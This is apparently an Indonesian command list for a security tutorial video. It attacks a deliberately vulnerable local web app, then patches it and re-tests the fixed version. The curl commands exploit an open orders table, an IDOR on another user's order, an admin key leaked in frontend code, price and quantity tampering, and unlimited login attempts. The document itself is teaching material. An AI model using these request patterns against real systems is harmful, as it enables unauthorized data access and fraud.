# Daftar perintah: meretas lalu menambal aplikasi hasil vibe coding

Urutan perintah persis seperti di video D37. Jalankan seluruh perintah dari folder `~/vibe-coding-aman-lab` (lihat [README.md](README.md)). Semua uji berjalan lokal di `127.0.0.1`.

## 1. Menyiapkan dan mencoba versi rentan

Buka satu terminal pertama untuk menyalakan server versi rentan (port `4010`):

```bash
node aplikasi-rentan/server.js
```

Di terminal kedua, lihat berkas proyek, cek katalog, lalu login sebagai Budi (bisa juga dibuka di browser `http://127.0.0.1:4010`):

```bash
find aplikasi-rentan -maxdepth 2 -type f | sort
curl -s http://127.0.0.1:4010/api/katalog
curl -s -X POST http://127.0.0.1:4010/api/login -H "Content-Type: application/json" -d '{"email":"budi@contoh.example","sandi":"budi123"}'
```

Simpan token Budi ke variabel shell untuk pengujian berikutnya:

```bash
TOKEN_BUDI=$(curl -s -X POST http://127.0.0.1:4010/api/login -H "Content-Type: application/json" -d '{"email":"budi@contoh.example","sandi":"budi123"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")
```

## 2. Meretas empat celah dalam 60 detik

Celah 1A (tabel terbuka tanpa login — pola RLS mati):

```bash
curl -s http://127.0.0.1:4010/api/pesanan
```

Celah 1B (IDOR / BOLA — Budi membuka pesanan #101 milik Sinta):

```bash
curl -s -H "Authorization: Bearer $TOKEN_BUDI" http://127.0.0.1:4010/api/pesanan/101
```

Celah 2 (kunci rahasia admin tertanam di kode frontend `app.js`):

```bash
curl -s http://127.0.0.1:4010/app.js | grep -n KUNCI_ADMIN
```

Celah 3 (harga dan jumlah dipercaya mentah-mentah dari browser):

```bash
curl -s -X POST http://127.0.0.1:4010/api/pesanan -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN_BUDI" -d '{"bukuId":1,"jumlah":1,"harga":1}'
curl -s -X POST http://127.0.0.1:4010/api/pesanan -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN_BUDI" -d '{"bukuId":1,"jumlah":-5}'
```

Celah 4 (ekspor admin memakai kunci bocor, nol header keamanan, dan login tanpa rate limit):

```bash
curl -s -H "x-admin-key: wb_rahasia_contoh_9941" http://127.0.0.1:4010/api/admin/ekspor | head -n 18
curl -sD - -o /dev/null http://127.0.0.1:4010/ | grep -iE 'HTTP/|content-security|x-frame|x-content-type'
for i in 1 2 3 4 5 6; do curl -s -o /dev/null -w "coba-$i: HTTP %{http_code}\n" -X POST http://127.0.0.1:4010/api/login -H "Content-Type: application/json" -d '{"email":"budi@contoh.example","sandi":"salah"}'; done
```

## 3. Audit dua lapis sebelum menambal

Jalankan audit statis berkas, lalu audit dinamis dua akun pada server yang berjalan:

```bash
python3 cek_keamanan.py aplikasi-rentan
python3 cek_keamanan.py --uji http://127.0.0.1:4010
```

## 4. Melihat empat tambalan di versi aman

Lihat potongan tambalan pada `aplikasi-aman/server.js`, contoh kebijakan RLS Supabase, dan kebersihan `.gitignore` + `app.js`:

```bash
sed -n '99,117p' aplikasi-aman/server.js
cat aplikasi-aman/kebijakan-rls-supabase.sql
cat aplikasi-aman/.gitignore && grep -n KUNCI aplikasi-aman/public/app.js || echo 'bersih: tidak ada kunci di app.js'
sed -n '119,137p' aplikasi-aman/server.js
sed -n '31,36p;139,150p' aplikasi-aman/server.js
```

## 5. Menyerang ulang versi yang sudah ditambal

Hentikan server rentan (Ctrl+C), lalu jalankan versi aman di port `4011`:

```bash
node aplikasi-aman/server.js
```

Di terminal kedua, ambil token Budi dari server aman lalu ulangi seluruh serangan dan pemeriksaan:

```bash
TOKEN_BUDI=$(curl -s -X POST http://127.0.0.1:4011/api/login -H "Content-Type: application/json" -d '{"email":"budi@contoh.example","sandi":"budi123"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")

curl -s -i http://127.0.0.1:4011/api/pesanan | head -n 10
curl -s -w "HTTP %{http_code}\n" -H "Authorization: Bearer $TOKEN_BUDI" http://127.0.0.1:4011/api/pesanan/101
curl -s -X POST http://127.0.0.1:4011/api/pesanan -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN_BUDI" -d '{"bukuId":1,"jumlah":1,"harga":1}'
curl -s -w "HTTP %{http_code}\n" -X POST http://127.0.0.1:4011/api/pesanan -H "Content-Type: application/json" -H "Authorization: Bearer $TOKEN_BUDI" -d '{"bukuId":1,"jumlah":-5}'
curl -s -w "HTTP %{http_code}\n" -H "Authorization: Bearer $TOKEN_BUDI" http://127.0.0.1:4011/api/admin/ekspor

python3 cek_keamanan.py aplikasi-aman
python3 cek_keamanan.py --uji http://127.0.0.1:4011
```
